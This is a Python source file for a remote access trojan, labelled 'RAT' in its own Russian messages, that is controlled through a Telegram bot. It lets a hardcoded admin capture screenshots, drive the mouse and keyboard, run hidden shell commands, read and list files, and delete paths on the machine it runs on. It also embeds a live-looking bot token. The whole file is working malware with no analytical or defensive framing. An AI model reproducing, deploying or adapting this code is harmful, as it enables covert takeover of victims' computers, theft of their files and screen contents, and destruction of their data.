import asyncio
import io
import logging
import os
import platform
import shutil
import subprocess
import sys
from pathlib import Path

from aiogram import Bot, Dispatcher, F
from aiogram.filters import Command
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
    BufferedInputFile, FSInputFile
)

from pynput.mouse import Controller as MouseCtrl, Button
from pynput.keyboard import Controller as KbCtrl, Key
import mss
from PIL import Image

# ==========================================================
BOT_TOKEN = "9061199629:AAG5qfQLF0x1FUPpqze6zcGI5VnNjp3ghHE"
ADMIN_IDS = [7593481431]
# ==========================================================

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
bot = Bot(token=BOT_TOKEN)
dp = Dispatcher()

mouse = MouseCtrl()
kb = KbCtrl()

def is_admin(event) -> bool:
    uid = event.from_user.id
    logging.info(f"Message from ID={uid} @{event.from_user.username} — admin={uid in ADMIN_IDS}")
    return uid in ADMIN_IDS

def move_rel(dx, dy):
    x, y = mouse.position
    mouse.position = (x + dx, y + dy)
    return f"Курсор: {x + dx}, {y + dy}"

def click(btn="left", double=False):
    b = {"left": Button.left, "right": Button.right, "middle": Button.middle}.get(btn, Button.left)
    mouse.click(b, 2 if double else 1)
    return f"Клик {btn}" + (" x2" if double else "")

def scroll(dy):
    mouse.scroll(0, dy)
    return f"Скролл {dy}"

def type_text(text):
    kb.type(text)
    return f"Набрано: {text[:40]}"

def press_key(name):
    key_map = {
        "enter": Key.enter, "space": Key.space, "tab": Key.tab,
        "esc": Key.esc, "backspace": Key.backspace, "delete": Key.delete,
        "up": Key.up, "down": Key.down, "left": Key.left, "right": Key.right,
        "ctrl": Key.ctrl, "alt": Key.alt, "shift": Key.shift, "win": Key.cmd,
        "f1": Key.f1, "f2": Key.f2, "f3": Key.f3, "f4": Key.f4,
        "f5": Key.f5, "f6": Key.f6, "f7": Key.f7, "f8": Key.f8,
        "f9": Key.f9, "f10": Key.f10, "f11": Key.f11, "f12": Key.f12,
    }
    k = key_map.get(name.lower())
    if not k:
        return f"Неизвестная клавиша: {name}"
    kb.press(k)
    kb.release(k)
    return f"Нажато: {name}"

def hotkey(combo):
    parts = [p.strip().lower() for p in combo.split("+")]
    key_map = {
        "ctrl": Key.ctrl, "alt": Key.alt, "shift": Key.shift, "win": Key.cmd,
        "tab": Key.tab, "esc": Key.esc, "enter": Key.enter,
        "f4": Key.f4, "f5": Key.f5, "f11": Key.f11,
    }
    pressed = []
    for p in parts:
        k = key_map.get(p)
        if k:
            kb.press(k); pressed.append(k)
        else:
            kb.press(p); pressed.append(p)
    for k in reversed(pressed):
        kb.release(k)
    return f"Комбинация: {combo}"

def get_pos():
    x, y = mouse.position
    return f"Курсор: {x}, {y}"

def screenshot_bytes():
    with mss.mss() as sct:
        monitor = sct.monitors[1]
        raw = sct.grab(monitor)
        img = Image.frombytes("RGB", raw.size, raw.bgra, "raw", "BGRX")
        buf = io.BytesIO()
        img.save(buf, format="PNG")
        return buf.getvalue()

def list_dir(path="."):
    try:
        p = Path(path).expanduser().resolve()
        if not p.exists():
            return f"Не существует: {p}"
        if p.is_file():
            return f"Файл: {p}\nРазмер: {p.stat().st_size} b"
        items = sorted(p.iterdir(), key=lambda x: (not x.is_dir(), x.name.lower()))
        out = [f"📁 {p}\n"]
        for it in items[:80]:
            out.append(f"📂 {it.name}/" if it.is_dir() else f"📄 {it.name} ({it.stat().st_size} b)")
        if len(items) > 80:
            out.append(f"…и ещё {len(items) - 80}")
        return "\n".join(out)
    except Exception as e:
        return f"Ошибка: {e}"

def read_file(path, limit=50000):
    try:
        p = Path(path).expanduser().resolve()
        if not p.is_file():
            return f"Не файл: {p}"
        with open(p, "rb") as f:
            data = f.read(limit)
        return data.decode("utf-8", errors="replace")
    except Exception as e:
        return f"Ошибка: {e}"

def delete_path(path):
    try:
        p = Path(path).expanduser().resolve()
        if not p.exists():
            return f"Не существует: {p}"
        if p.is_dir():
            shutil.rmtree(p)
        else:
            p.unlink()
        return f"Удалено: {p}"
    except Exception as e:
        return f"Ошибка: {e}"

def run_cmd(cmd, timeout=30):
    try:
        proc = subprocess.run(
            cmd, shell=True, capture_output=True, timeout=timeout,
            creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0)
        )
        out = proc.stdout.decode("cp866", errors="replace")
        err = proc.stderr.decode("cp866", errors="replace")
        res = f"$ {cmd}\n"
        if out:
            res += f"[OUT]\n{out[:2500]}\n"
        if err:
            res += f"[ERR]\n{err[:1000]}\n"
        res += f"[CODE] {proc.returncode}"
        return res
    except subprocess.TimeoutExpired:
        return f"$ {cmd}\nTimeout"
    except Exception as e:
        return f"Ошибка: {e}"

def mouse_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="⬆️ 20", callback_data="m:dy:-20"),
         InlineKeyboardButton(text="⬇️ 20", callback_data="m:dy:20")],
        [InlineKeyboardButton(text="⬅️ 20", callback_data="m:dx:-20"),
         InlineKeyboardButton(text="➡️ 20", callback_data="m:dx:20")],
        [InlineKeyboardButton(text="🖱 ЛКМ", callback_data="c:left"),
         InlineKeyboardButton(text="🖱 ПКМ", callback_data="c:right")],
        [InlineKeyboardButton(text="🖱 2x", callback_data="c:double"),
         InlineKeyboardButton(text="📍 Pos", callback_data="m:pos")],
        [InlineKeyboardButton(text="🔼 Scroll", callback_data="m:up"),
         InlineKeyboardButton(text="🔽 Scroll", callback_data="m:down")],
        [InlineKeyboardButton(text="📸 Screen", callback_data="m:screen")],
    ])

def main_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🖱 Mouse", callback_data="open:mouse"),
         InlineKeyboardButton(text="📸 Screen", callback_data="open:screen")],
        [InlineKeyboardButton(text="⌨️ Keyboard", callback_data="open:kb"),
         InlineKeyboardButton(text="💻 Shell", callback_data="open:shell")],
        [InlineKeyboardButton(text="📁 Files", callback_data="open:files"),
         InlineKeyboardButton(text="ℹ️ Info", callback_data="open:info")],
    ])

def kb_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="Enter", callback_data="k:enter"),
         InlineKeyboardButton(text="Tab", callback_data="k:tab"),
         InlineKeyboardButton(text="Esc", callback_data="k:esc")],
        [InlineKeyboardButton(text="Backspace", callback_data="k:backspace"),
         InlineKeyboardButton(text="Delete", callback_data="k:delete")],
        [InlineKeyboardButton(text="Ctrl", callback_data="k:ctrl"),
         InlineKeyboardButton(text="Alt", callback_data="k:alt"),
         InlineKeyboardButton(text="Shift", callback_data="k:shift")],
        [InlineKeyboardButton(text="Alt+Tab", callback_data="k:alt+tab"),
         InlineKeyboardButton(text="Alt+F4", callback_data="k:alt+f4"),
         InlineKeyboardButton(text="Ctrl+Tab", callback_data="k:ctrl+tab")],
        [InlineKeyboardButton(text="Win", callback_data="k:win")],
    ])

@dp.message(Command("start"))
async def cmd_start(message: Message):
    if not is_admin(message):
        return
    await message.answer(
        "🖥 <b>RAT активен</b>\n\n"
        "/mouse — пульт мыши\n"
        "/screen — скриншот\n"
        "/shell &lt;cmd&gt; — команда\n"
        "/ls [путь] — файлы\n"
        "/cat &lt;файл&gt; — прочитать\n"
        "/rm &lt;путь&gt; — удалить\n"
        "/type &lt;текст&gt; — набрать\n"
        "/press &lt;key&gt; — нажать\n"
        "/hotkey &lt;alt+f4&gt; — комбинация\n"
        "/pos — позиция курсора\n"
        "/info — инфо",
        parse_mode="HTML", reply_markup=main_kb()
    )

@dp.message(Command("mouse"))
async def cmd_mouse(message: Message):
    if not is_admin(message):
        return
    await message.answer("🎮 Пульт мыши:", reply_markup=mouse_kb())

@dp.message(Command("screen"))
async def cmd_screen(message: Message):
    if not is_admin(message):
        return
    buf = await asyncio.to_thread(screenshot_bytes)
    await message.answer_photo(BufferedInputFile(buf, filename="screen.png"), caption="📸 Экран")

@dp.message(Command("pos"))
async def cmd_pos(message: Message):
    if not is_admin(message):
        return
    await message.answer(get_pos())

@dp.message(Command("type"))
async def cmd_type(message: Message):
    if not is_admin(message):
        return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        await message.answer("Использование: /type <текст>")
        return
    await message.answer(type_text(parts[1]))

@dp.message(Command("press"))
async def cmd_press(message: Message):
    if not is_admin(message):
        return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        await message.answer("Использование: /press enter")
        return
    await message.answer(press_key(parts[1]))

@dp.message(Command("hotkey"))
async def cmd_hotkey(message: Message):
    if not is_admin(message):
        return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        await message.answer("Использование: /hotkey alt+f4")
        return
    await message.answer(hotkey(parts[1]))

@dp.message(Command("shell"))
async def cmd_shell(message: Message):
    if not is_admin(message):
        return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        await message.answer("Использование: /shell <cmd>")
        return
    msg = await message.answer("⏳ Выполняю…")
    result = await asyncio.to_thread(run_cmd, parts[1])
    await msg.edit_text(f"<pre>{result[:4000]}</pre>", parse_mode="HTML")

@dp.message(Command("ls"))
async def cmd_ls(message: Message):
    if not is_admin(message):
        return
    parts = message.text.split(maxsplit=1)
    path = parts[1] if len(parts) > 1 else "."
    await message.answer(f"<pre>{list_dir(path)[:4000]}</pre>", parse_mode="HTML")

@dp.message(Command("cat"))
async def cmd_cat(message: Message):
    if not is_admin(message):
        return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        await message.answer("Использование: /cat <файл>")
        return
    await message.answer(f"<pre>{read_file(parts[1])[:4000]}</pre>", parse_mode="HTML")

@dp.message(Command("rm"))
async def cmd_rm(message: Message):
    if not is_admin(message):
        return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        await message.answer("Использование: /rm <путь>")
        return
    await message.answer(delete_path(parts[1]))

@dp.message(Command("info"))
async def cmd_info(message: Message):
    if not is_admin(message):
        return
    info = (
        f"OS: {platform.system()} {platform.release()}\n"
        f"User: {os.getlogin()}\n"
        f"CWD: {os.getcwd()}\n"
        f"Python: {sys.version.split()[0]}"
    )
    await message.answer(f"<pre>{info}</pre>", parse_mode="HTML")

@dp.callback_query()
async def cb_handler(cb: CallbackQuery):
    if not is_admin(cb):
        await cb.answer()
        return
    data = cb.data or ""

    if data == "open:mouse":
        await cb.message.answer("🎮 Пульт мыши:", reply_markup=mouse_kb())
        await cb.answer()
    elif data == "open:screen":
        await cb.answer("Скриншот…")
        buf = await asyncio.to_thread(screenshot_bytes)
        await cb.message.answer_photo(BufferedInputFile(buf, filename="screen.png"), caption="📸 Экран")
    elif data == "open:kb":
        await cb.message.answer("⌨️ Клавиатура:", reply_markup=kb_kb())
        await cb.answer()
    elif data == "open:shell":
        await cb.message.answer("💻 Напиши: /shell <команда>")
        await cb.answer()
    elif data == "open:files":
        await cb.message.answer("📁 Напиши: /ls <путь>")
        await cb.answer()
    elif data == "open:info":
        await cmd_info(cb.message)
        await cb.answer()
    elif data.startswith("m:"):
        _, action, *args = data.split(":")
        if action == "dx":
            res = move_rel(int(args[0]), 0)
        elif action == "dy":
            res = move_rel(0, int(args[0]))
        elif action == "pos":
            res = get_pos()
        elif action == "up":
            res = scroll(3)
        elif action == "down":
            res = scroll(-3)
        elif action == "screen":
            await cb.answer("Скриншот…")
            buf = await asyncio.to_thread(screenshot_bytes)
            await cb.message.answer_photo(BufferedInputFile(buf, filename="screen.png"), caption="📸 Экран")
            return
        else:
            res = "?"
        await cb.answer(res[:200])
    elif data.startswith("c:"):
        _, btn = data.split(":")
        res = click("left", double=True) if btn == "double" else click(btn)
        await cb.answer(res[:200])
    elif data.startswith("k:"):
        _, combo = data.split(":", 1)
        res = hotkey(combo) if "+" in combo else press_key(combo)
        await cb.answer(res[:200])
    else:
        await cb.answer("?")

async def main():
    logging.info("RAT запущен")
    await dp.start_polling(bot)

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except (KeyboardInterrupt, SystemExit):
        logging.info("RAT остановлен")